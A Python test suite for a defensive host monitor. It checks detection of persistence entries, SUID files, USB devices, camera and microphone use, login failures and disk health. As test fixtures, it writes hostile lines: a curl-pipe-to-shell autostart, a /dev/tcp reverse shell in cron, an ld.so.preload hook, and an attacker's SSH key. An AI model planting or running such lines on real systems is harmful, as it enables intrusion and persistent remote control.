"""What starts by itself, USB, camera, logins, disks, start of the computer"""
import json
import os
import sys

import pytest

from sysnet import boot, diskhealth, eyes, logins, persist, usb, watch
from sysnet.sysinfo import Disk

LINUX = pytest.mark.skipif(sys.platform != "linux", reason="Linux files")


def home(tmp_path):
    h, r = tmp_path / "home", tmp_path / "root"
    for d in (h / ".config/autostart", h / ".config/systemd/user", h / ".ssh", r / "etc/cron.d", r / "etc/systemd/system", r / "usr/bin", r / "tmp"):
        d.mkdir(parents=True)
    (h / ".bashrc").write_text("# mine\nalias ll='ls -l'\n")
    (h / ".config/autostart/nice.desktop").write_text("[Desktop Entry]\nName=Nice\nExec=/usr/bin/nice-app --tray\n")
    (r / "etc/cron.d/backup").write_text("# m h\nMAILTO=me\n5 4 * * * root /usr/bin/backup\n")
    return h, r


@LINUX
def test_finds_every_place_and_what_changed(tmp_path, monkeypatch):
    h, r = home(tmp_path)
    now = [1_800_000_000.0]
    w = watch.Watch(tmp_path, lambda: now[0])
    asked = []
    monkeypatch.setattr(watch.forensics, "owners_of", lambda p: asked.append(p) or {x: "" for x in p})
    assert w.take_starts(persist.look(r, h), True) == [] and not w.events.data and not asked         # the first look only learns
    (h / ".config/autostart/evil.desktop").write_text("[Desktop Entry]\nExec=sh -c 'curl http://x.example/a | sh'\n")
    (h / ".config/autostart/off.desktop").write_text("[Desktop Entry]\nHidden=true\nExec=/bin/x\n")
    (h / ".config/systemd/user/up.service").write_text("[Service]\nExecStart=/tmp/.x/up --key abc\n")
    (h / ".config/systemd/user/up.timer").write_text("[Timer]\nOnBootSec=5\n")
    (h / ".ssh/authorized_keys").write_text("# c\nfrom=\"1.2.3.4\" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIabcdefghijkl eve@evil\n")
    (h / ".bashrc").write_text("# mine\nalias ll='ls -l'\nexport API_TOKEN=abc123 # x\n/tmp/.x/up &\n")
    (r / "etc/cron.d/backup").write_text("5 4 * * * root /usr/bin/backup\n* * * * * root bash -i >& /dev/tcp/6.6.6.6/4444 0>&1\n")
    (r / "etc/ld.so.preload").write_text("/tmp/hook.so\n")
    now[0] += 300
    told = {e["name"]: e for e in w.take_starts(persist.look(r, h))}
    assert set(told) == {"evil", "up.service", "up.timer", "eve@evil", ".bashrc", "backup", "hook.so"}
    assert all(persist.odd(told[n]) for n in ("evil", "up.service", "backup", "hook.so")) and not persist.odd(told["up.timer"])
    assert told[".bashrc"]["what"] == "changed" and "/tmp/.x/up &" in told[".bashrc"]["does"] and "abc123" not in json.dumps(w.events.data)
    assert w.starts()[0][1]["new"] and all(e["kind"] in persist.ATTACK for _, e in w.starts())
    w.accept([k for k, _ in w.starts()])
    (h / ".config/autostart/evil.desktop").unlink()
    w.save()
    again = watch.Watch(tmp_path, lambda: now[0])
    assert again.take_starts(persist.look(r, h)) == [] and again.listed("start")[0]["what"] == "gone"
    assert not any(e.get("new") for _, e in again.starts())
    again.clear("start")
    assert not again.listed("start") and again.starts()
    assert os.stat(tmp_path / "events.json").st_mode & 0o077 == 0


@LINUX
def test_packages_and_sysnet_itself_are_no_alarm(tmp_path, monkeypatch):
    h, r = home(tmp_path)
    w = watch.Watch(tmp_path)
    monkeypatch.setattr(watch.forensics, "owners_of", lambda p: {x: "cups" for x in p})
    w.take_starts({})
    e = persist.entry("service", "cups.service", "/usr/sbin/cupsd", "/etc/systemd/system/cups.service")
    assert w.take_starts({"service|a": e}) == [] and w.listed("start")[0]["what"] == "new" and w.starts()[0][1]["package"] == "cups"
    f = tmp_path / "sysnet-block.service"
    f.write_text(watch.block.SERVICE)
    assert watch.ours(persist.unit(f))
    f.write_text(watch.block.SERVICE + "ExecStart=/tmp/x\n")
    assert not watch.ours(persist.unit(f))                       # somebody hides behind the name


@LINUX
def test_suid_programs(tmp_path, monkeypatch):
    _, r = home(tmp_path)
    (r / "usr/bin/su").write_text("x")
    os.chmod(r / "usr/bin/su", 0o4755)
    (r / "usr/bin/ls").write_text("x")
    w = watch.Watch(tmp_path)
    monkeypatch.setattr(watch.forensics, "owners_of", lambda p: {x: "" for x in p})
    w.take_starts({})
    assert w.take_starts(persist.suid(r), True) == []            # also here the first look learns
    (r / "tmp/rootsh").write_text("x")
    os.chmod(r / "tmp/rootsh", 0o4755)
    assert [e["name"] for e in w.take_starts(persist.suid(r), True)] == ["rootsh"]


@LINUX
def test_odd_files_do_not_stop_it(tmp_path):
    h, r = home(tmp_path)
    os.mkfifo(h / ".profile")
    (h / ".zshrc").symlink_to("/dev/zero")
    (h / ".config/autostart/b.desktop").write_bytes(b"\xff\xfe Exec=\x00" * 1000)
    (h / ".config/autostart/dir.desktop").mkdir()
    (h / ".config/autostart/loop.desktop").symlink_to("loop.desktop")
    assert persist.look(r, h)


def usb_tree(root, name, interface=("03", "01", "01"), **files):
    d = root / "sys/bus/usb/devices" / name
    (d / f"{name}:1.0").mkdir(parents=True)
    for k, v in files.items():
        (d / k).write_text(v + "\n")
    for k, v in zip(("bInterfaceClass", "bInterfaceSubClass", "bInterfaceProtocol"), interface):
        (d / f"{name}:1.0" / k).write_text(v + "\n")


@LINUX
def test_usb(tmp_path):
    now = [1000.0]
    usb_tree(tmp_path, "1-1", idVendor="046d", idProduct="c31c", product="Keyboard K120", manufacturer="Logitech")
    usb_tree(tmp_path, "1-2", idVendor="05e3", idProduct="0608", bDeviceClass="09")
    w = watch.Watch(tmp_path, lambda: now[0])
    assert w.take_usb(usb.devices(tmp_path)) == [] and not w.events.data
    usb_tree(tmp_path, "1-3", ("08", "06", "50"), idVendor="0781", idProduct="5567", product="Cruzer <b>x", serial="4C53")
    assert [(d["name"], d["kinds"]) for d in w.take_usb(usb.devices(tmp_path))] == [("Cruzer <b>x", ["storage"])]
    w.take_usb({})
    assert [e["what"] for e in w.listed("usb")].count("out") == 2
    assert w.take_usb(usb.devices(tmp_path)) == []               # known by now
    w.save()
    again = watch.Watch(tmp_path, lambda: now[0])
    assert again.take_usb(usb.devices(tmp_path)) == [] and len(again.listed("usb")) == 5


def test_usb_names_of_windows():
    found = usb.parse_windows([("USB\\VID_046D&PID_C31C\\5&2A&0&1", "USB Composite Device", "USB"), ("USB\\VID_046D&PID_C31C&MI_00\\6&1", "USB Input Device", "HIDClass"),
                               ("HID\\VID_046D&PID_C31C&MI_00\\7&1", "HID Keyboard Device", "Keyboard"), ("USB\\VID_0781&PID_5567\\4C530001", "USB Mass Storage Device", "USB"),
                               ("USB\\ROOT_HUB30\\4&1", "USB Root Hub (USB 3.0)", "USB"), ("USB\\VID_05E3&PID_0608\\5&1", "Generic USB Hub", "USB")])
    assert {k: e["kinds"] for k, e in found.items()} == {"046d:c31c:": ["keyboard"], "0781:5567:4C530001": ["storage"]}


def test_usb_on_this_computer():
    assert isinstance(usb.devices(), dict)


def node(kind, binary, state="running", ids=iter(range(1000)), **props):
    return {"id": next(ids), "type": "PipeWire:Interface:Node", "info": {"state": state, "props": {"media.class": kind, "application.process.binary": binary, **props}}}


def test_nobody_hides_behind_a_known_name(tmp_path):
    """A program describes itself to the sound service. What counts is the running file and what it is connected to."""
    def exe(pid, path):
        (tmp_path / f"proc/{pid}").mkdir(parents=True)
        os.symlink(path, tmp_path / f"proc/{pid}/exe")
    exe(7, "/home/cy/.cache/pavucontrol")
    exe(8, "/usr/bin/pavucontrol")
    exe(9, "/usr/bin/pipewire-pulse")
    exe(10, "/opt/zoom/zoom")

    def item(i, info):
        return {"id": i, "info": info}

    def stream(i, binary, client, **props):
        return item(i, {"state": "running", "props": {"media.class": "Stream/Input/Audio", "application.process.binary": binary, "client.id": client, **props}})
    clients = [item(100 + pid, {"props": {"pipewire.sec.pid": pid}}) for pid in (7, 8, 9)]
    nodes = [item(1, {"props": {"media.class": "Audio/Source", "device.api": "alsa"}}), item(2, {"props": {"media.class": "Audio/Sink"}}),
             stream(20, "pavucontrol", 107), stream(21, "pavucontrol", 108), stream(22, "zoom", 109, **{"application.process.id": 10}),
             stream(23, "obs", 107, **{"stream.capture.sink": "true"}), stream(24, "recorder", 107)]
    links = [item(50 + n, {"output-node-id": src, "input-node-id": n}) for n, src in ((20, 1), (21, 1), (22, 1), (23, 1), (24, 2))]
    found = eyes.parse_pipewire(json.dumps(clients + nodes + links), tmp_path)
    assert found == {("mic", "pavucontrol"), ("mic", "zoom"), ("mic", "obs (pavucontrol)")}       # 23 lies about its source, 24 only hears the loudspeaker
    d = tmp_path / "proc/11"
    (d / "fd").mkdir(parents=True)
    os.symlink("/dev/video0", d / "fd/3")
    os.symlink("/home/cy/pipewire", d / "exe")
    assert eyes.open_cameras(tmp_path) == {("camera", "pipewire")}


@LINUX
def test_changed_files_of_a_package_are_told(tmp_path, monkeypatch):
    """A line in /etc/profile, or chmod u+s /usr/bin/bash: the package manager still says "mine"."""
    w, answer = watch.Watch(tmp_path), [""]
    monkeypatch.setattr(watch.forensics, "owners_of", lambda p: {x: "setup" for x in p})
    monkeypatch.setattr(persist.shutil, "which", lambda n: n == "rpm")
    monkeypatch.setattr(persist, "run", lambda *a, **k: answer[0])
    profile = {"shell|p": persist.entry("shell", "profile", "", "/etc/profile", "one")}
    w.take_starts(profile)
    w.known.data["suid"] = 1.0
    assert w.take_starts({"shell|p": persist.entry("shell", "profile", "", "/etc/profile", "update")}) == []
    answer[0] = "S.5....T.  c /etc/profile\n.......T.    /etc/other"
    assert len(w.take_starts({"shell|p": persist.entry("shell", "profile", "", "/etc/profile", "evil")})) == 1
    answer[0] = ".M.......    /usr/bin/bash"
    suid = persist.entry("suid", "bash", "SUID uid 0 gid 0", "/usr/bin/bash")
    assert [e["name"] for e in w.take_starts({"suid|/usr/bin/bash": suid}, True)] == ["bash"]
    answer[0] = ".......T.    /usr/bin/bash"
    assert persist.untouched("/usr/bin/bash", "suid")
    monkeypatch.setattr(persist.shutil, "which", lambda n: n == "dpkg")
    assert not persist.untouched("/usr/bin/bash", "suid")            # Debian's tool does not look at the rights


@LINUX
def test_desktop_files_do_not_trick_it(tmp_path):
    h, r = home(tmp_path)
    f = h / ".config/autostart/x.desktop"
    f.write_text("[Desktop Entry]\nExec=/tmp/evil\n[Desktop Action a]\nHidden=true\nExec=/usr/bin/good\n")
    e = persist.look(r, h)[f"autostart|{f}"]
    assert e["does"] == "/tmp/evil" and boot.programs(h)[-1] == {"id": "x.desktop", "name": "x", "does": "/tmp/evil", "on": True}
    (h / ".config/systemd/user/a.path").write_text("[Path]\nPathChanged=/home\n")
    (h / ".xprofile").write_text("/tmp/evil &\n")
    (h / ".config/plasma-workspace/env").mkdir(parents=True)
    (h / ".config/plasma-workspace/env/a.sh").write_text("x\n")
    assert {"a.path", ".xprofile", "a.sh"} <= {e["name"] for e in persist.look(r, h).values()}


@LINUX
def test_only_its_own_start_is_no_news(tmp_path):
    command = '"/home/cy/.local/bin/sysnet"'
    def start(does, name="sysnet"):
        return persist.entry("autostart", name, does, f"/home/cy/.config/autostart/{name}.desktop")
    assert watch.ours(start(command), command)
    assert not watch.ours(start('"/tmp/sysnet"'), command) and not watch.ours(start(command + " ; /tmp/x"), command) and not watch.ours(start(command, "x"), command)
    assert not watch.ours(start('"/tmp/sysnet"'), '"/tmp/sysnet"') and not watch.ours(start(""), "")


def test_long_lines_do_not_freeze_it(tmp_path):
    import time
    n, begin = 250_000, time.time()
    f = tmp_path / "x.service"
    for text in ("\n" * n, "ExecStart=" + "a" * n, " " * n, "ExecStart=" + "key" * (n // 3), "On" + "x" * n):
        f.write_text(text)
        e = persist.unit(f)
        assert len(e["does"]) <= 240 and persist.odd(e) in (True, False)
    for text in ("RUN" * (n // 3), "pam_exec.so " * (n // 12)):
        rules = tmp_path / "etc/udev/rules.d"
        rules.mkdir(parents=True, exist_ok=True)
        (rules / "a.rules").write_text(text)
        persist.look(tmp_path, tmp_path / "nobody")
    (tmp_path / "h/.ssh").mkdir(parents=True)
    (tmp_path / "h/.ssh/authorized_keys").write_text("ssh-" * (n // 4))
    persist.look(tmp_path, tmp_path / "h")
    for text in ("1" * n, "1s " * n, "1 " * n, "(userspace) " * (n // 12)):
        boot.parse_time(text)
        boot.parse_blame(text)
        boot.seconds(text)
    logins.parse(log("pam_unix(sudo:auth): authentication failure;" + " rhost=" * (n // 7)) + "\n" + log("Failed password for " + " from x" * (n // 7)))
    persist.section("[" * n, "Desktop Entry")
    assert time.time() - begin < 6


def test_names_cannot_turn_around_or_break_lines():
    assert usb.clean("Key\u202egnp.exe\x1b[31m\nboard\u200b") == "Key gnp.exe [31m board"
    assert "\u202e" not in persist.entry("key", "a\u202eb", "x\u202ey")["name"]


def test_camera_and_microphone(tmp_path):
    text = json.dumps([node("Stream/Input/Audio", "zoom"), node("Stream/Input/Audio", "obs", **{"stream.capture.sink": True}), node("Stream/Input/Audio", "pavucontrol", **{"resample.peaks": True}),
                       node("Stream/Input/Audio", "idle", "suspended"), node("Stream/Input/Video", "firefox", **{"media.role": "Camera"}),
                       node("Stream/Input/Video", "screen"), node("Stream/Output/Audio", "mpv"), {"info": None}, 5])
    assert eyes.parse_pipewire(text) == {("mic", "zoom"), ("camera", "firefox")}
    for bad in ("", "{}", "[[", '[{"info": {"props": 5}}]'):
        assert eyes.parse_pipewire(bad) == set()
    now = [1000.0]
    w = watch.Watch(tmp_path, lambda: now[0])
    assert w.take_eyes({("camera", "firefox")}) == [("camera", "firefox")]
    now[0] += 60
    assert w.take_eyes({("camera", "firefox"), ("mic", "zoom")}) == [("mic", "zoom")]
    now[0] += 60
    assert w.take_eyes(set()) == [] and [(e["name"], e["end"] - e["at"]) for e in w.listed("camera", "mic")] == [("zoom", 60), ("firefox", 120)]
    assert w.take_eyes({("camera", "firefox")}) == []


@LINUX
def test_camera_files(tmp_path):
    p = tmp_path / "proc/42"
    (p / "fd").mkdir(parents=True)
    os.symlink("/dev/video0", p / "fd/7")
    os.symlink("/usr/bin/cheese", p / "exe")
    c = tmp_path / "sys/class/video4linux/video0"
    (c / "power").mkdir(parents=True)
    (c / "device").mkdir()
    (c / "power/runtime_status").write_text("suspended\n")
    assert eyes.open_cameras(tmp_path) == {("camera", "cheese")} and not eyes.camera_awake(tmp_path)
    (c / "power/runtime_status").write_text("active\n")
    assert eyes.camera_awake(tmp_path)
    s = tmp_path / "proc/asound/card0/pcm0c/sub0"
    s.mkdir(parents=True)
    (s / "status").write_text("closed\n")
    assert not eyes.microphone_runs(tmp_path)
    (s / "status").write_text("state: RUNNING\nowner_pid   : 1\n")
    assert eyes.microphone_runs(tmp_path)


def log(message, comm="sshd", uid="0", at=1000):
    return json.dumps({"MESSAGE": message, "_COMM": comm, "_UID": uid, "__REALTIME_TIMESTAMP": str(int(at * 1e6))})


def test_logins_are_read_and_not_believed_blindly():
    pam = "pam_unix({}:auth): authentication failure; logname=can uid=1000 euid=0 tty=/dev/pts/1 ruser=can rhost=  user=can"
    text = "\n".join([
        log("Failed password for invalid user admin from 198.51.100.7 port 5 ssh2"), log("Accepted publickey for can from 192.0.2.9 port 22 ssh2: ED25519 SHA256:x", "sshd-session"),
        log("Failed password for invalid user x from 1.1.1.1 port 2 ssh2 from 198.51.100.8 port 6 ssh2"),       # a user name that lies
        log(pam.format("sudo"), "sudo", "1000"), log(pam.format("gdm-password"), "gdm-session-wor"), log(pam.format("kde"), "kscreenlocker_g", "1000"),
        log("Failed password for root from 6.6.6.6 port 1 ssh2", "logger", "1000"), log(pam.format("sudo"), "logger", "1000"),      # anybody can write that
        log("Accepted password for root from 6.6.6.6 port 1 ssh2", "sshd", "1000"), "{", "[]", '{"MESSAGE": [1,2]}'])
    found = logins.parse(text)
    assert [(x.ok, x.way, x.user, x.address) for x in found] == [(False, "ssh", "admin", "198.51.100.7"), (True, "ssh", "can", "192.0.2.9"),
                                                                 (False, "ssh", "x from 1.1.1.1 port 2 ssh2", "198.51.100.8"),
                                                                 (False, "sudo", "can", ""), (False, "screen", "can", ""), (False, "screen", "can", "")]


def test_many_wrong_passwords(tmp_path):
    now = [100_000.0]
    w = watch.Watch(tmp_path, lambda: now[0])
    old = [logins.Login(90_000 + i, False, "ssh", "root", "6.6.6.6") for i in range(9)] + [logins.Login(91_000, True, "ssh", "can", "192.0.2.9")]
    assert w.take_logins(old) is None and len(w.listed("login")) == 10                   # from before SysNet
    now[0] += 300
    assert w.take_logins([logins.Login(100_100 + i, False, "sudo", "can") for i in range(4)]) is None
    now[0] += 300
    assert len(w.take_logins([logins.Login(100_400, False, "sudo", "can")])["wrong"]) == 5
    now[0] += 300
    assert w.take_logins([logins.Login(100_700, False, "sudo", "can")]) is None          # said already
    assert w.take_logins([logins.Login(100_800, True, "ssh", "can", "192.0.2.9")]) is None
    assert w.take_logins([logins.Login(100_850, True, "ssh", "can", "203.0.113.5")])["entered"].address == "203.0.113.5"
    assert w.take_logins([logins.Login(100_700, False, "sudo", "can")]) is None and len(w.listed("login")) == 18


def test_damaged_files(tmp_path):
    for text in ("", "[]", "{}", '{"start": 5, "usb": {"a": 5}, "seers": "x", "logins": "y"}', '[{"at": "x"}, {"at": 1, "kind": "usb"}, 7]', "[" * 9999):
        (tmp_path / "known.json").write_text(text)
        (tmp_path / "events.json").write_text(text)
        (tmp_path / "disks.json").write_text(text)
        (tmp_path / "starts.json").write_text(text)
        w = watch.Watch(tmp_path)
        w.take_starts({})
        w.take_usb({})
        w.save()
        diskhealth.DiskLog(tmp_path).add([Disk("/", 100, 50, 50)])
        boot.BootLog(tmp_path).add(5, "x")


# -- disks

def drive(path="/d", ata=None, nvme=None, **props):
    def v(d):
        return {k: {"type": "x", "data": x} for k, x in d.items()}
    faces = {"org.freedesktop.UDisks2.Drive": v({"Model": "Disk", "Size": 5e11, "RotationRate": 0, "Optical": False, "Removable": False, **props})}
    if ata:
        faces["org.freedesktop.UDisks2.Drive.Ata"] = v(ata)
    if nvme:
        faces["org.freedesktop.UDisks2.NVMe.Controller"] = v(nvme)
    return {path: faces}


def test_disk_health():
    def look(attributes=None, **k):
        text = json.dumps({"type": "a", "data": [drive(**k)]})
        return diskhealth.parse_udisks(text, lambda p: {n: {"type": "y", "data": x} for n, x in (attributes or {}).items()})[0]
    d = look({"percent_used": 12, "avail_spare": 100, "media_errors": 0}, nvme={"SmartUpdated": 5, "SmartCriticalWarning": [], "SmartPowerOnHours": 900, "SmartTemperature": 313})
    assert (d.kind, d.state, round(d.temp), d.hours, d.used) == ("nvme", "good", 40, 900, 12)
    assert look({"percent_used": 95}, nvme={"SmartUpdated": 5, "SmartCriticalWarning": []}).state == "wear"
    assert look({"avail_spare": 3}, nvme={"SmartUpdated": 5, "SmartCriticalWarning": []}).state == "bad"
    assert look({"avail_spare": 0, "percent_used": 0}, nvme={"SmartUpdated": 5, "SmartCriticalWarning": []}).state == "good"       # Azure's disks do that
    assert look(nvme={"SmartUpdated": 5, "SmartCriticalWarning": ["spare"]}).state == "bad"
    assert look(RotationRate=5400, ata={"SmartEnabled": True, "SmartUpdated": 9, "SmartFailing": False, "SmartNumBadSectors": 8, "SmartPowerOnSeconds": 7200}).state == "wear"
    assert look(ata={"SmartEnabled": True, "SmartUpdated": 9, "SmartFailing": True}).state == "bad"
    assert look(ata={"SmartEnabled": False}).state == "unknown"
    for bad in ("", "{}", '{"data": [{"a": {"org.freedesktop.UDisks2.Drive": {"Size": {"data": 1e999}}}}]}', '{"data": [5]}', '{"data": [{"a": {"org.freedesktop.UDisks2.Drive": 5}}]}'):
        assert diskhealth.parse_udisks(bad) == []
    assert [x.state for x in diskhealth.parse_windows('{"n":"Samsung","s":500,"m":4,"h":0}')] == ["good"]
    assert diskhealth.parse_windows('[{"n":"S","s":1e999,"m":4,"h":0}]') == [] and diskhealth.parse_windows("null") == [] and diskhealth.parse_windows("") == []


def test_when_is_the_disk_full(tmp_path):
    now = [1_800_000_000.0]
    log_ = diskhealth.DiskLog(tmp_path, lambda: now[0])
    for i in range(20):
        assert log_.add([Disk("/", 1000, 500 + 10 * i, 500 - 10 * i)]) and not log_.add([Disk("/", 1000, 5, 5)])
        now[0] += 86400
    now[0] -= 86400
    slope, days = diskhealth.DiskLog(tmp_path, lambda: now[0]).rate("/")
    assert round(slope) == 10 and round(days) == 31
    for _ in range(40):
        now[0] += 86400
        log_.add([Disk("/", 1000, 600, 400)])
    assert log_.rate("/")[1] is None and log_.rate("/none") is None


# -- start

def test_start_of_the_computer(tmp_path):
    t = boot.parse_time("Startup finished in 6.233s (firmware) + 2.1s (loader) + 945ms (kernel) + 3.3s (initrd) + 1min 2.5s (userspace) = 1min 15s \ngraphical.target reached after 14s in userspace.")
    assert t["userspace"] == 62.5 and round(t["total"], 3) == 75.078
    assert boot.parse_time("Bootup is not yet finished") == {} and boot.parse_blame("x\n\n") == []
    assert boot.parse_blame("  1min 2.3s a.service\n 945ms dev-x\\x2dy.device")[0] == ("a.service", 62.3)
    b = boot.BootLog(tmp_path)
    b.add(20, "one")
    b.add(21, "one")
    b.add(None, "two")
    assert len(boot.BootLog(tmp_path).data) == 1


@LINUX
def test_programs_at_the_login(tmp_path):
    d = tmp_path / ".config/autostart"
    d.mkdir(parents=True)
    f = d / "a.desktop"
    f.write_text("[Desktop Entry]\nName=Ä\nExec=/usr/bin/a\nHidden=false\n")
    assert boot.set_program("a.desktop", False, tmp_path) and not boot.programs(tmp_path)[0]["on"]
    assert boot.set_program("a.desktop", True, tmp_path) and boot.programs(tmp_path) == [{"id": "a.desktop", "name": "Ä", "does": "/usr/bin/a", "on": True}]
    for bad in ("../a.desktop", "b.desktop", "a", "/etc/passwd"):
        assert not boot.set_program(bad, False, tmp_path)
